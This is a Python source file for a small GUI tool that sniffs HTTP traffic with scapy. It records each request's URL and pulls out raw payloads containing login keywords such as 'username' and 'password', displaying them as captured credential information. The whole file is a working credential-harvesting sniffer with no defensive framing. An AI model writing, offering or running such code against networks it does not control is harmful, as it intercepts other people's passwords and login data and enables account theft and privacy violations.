import scapy.all as scapy
from scapy.layers import http
import customtkinter as tk
import threading

stop_event = threading.Event()

def stop():
    stop_event.set()

def sniff(interface, log : tk.CTkTextbox):
    scapy.sniff(iface=interface, store=False, prn=lambda packet: process_packet(packet, log), stop_filter=lambda: stop_event.is_set())
    
    stop_event.clear()
    print('stopped sniffing')

def get_url(packet):
    return (packet[http.HTTPRequest].Host + packet[http.HTTPRequest].Path).decode('utf-8')


def process_packet(packet, log : tk.CTkTextbox):
    if packet.haslayer(http.HTTPRequest):
        url = get_url(packet)
        cred = get_credentials(packet)
        if cred:
            log.insert(tk.END, f'http url is : {url}\n\n')
            log.insert(tk.END, f'print possible credential information:\n{cred}\n\n')
            log.update()




keywords = ('username', 'user', 'uname', 'login', 'password', 'pass', 'signin', 'name')

def get_credentials(packet):
    if packet.haslayer(scapy.Raw):
        field_load = packet[scapy.Raw].load.decode('utf-8')
        for keyword in keywords:
            if keyword in field_load:
                return field_load
                
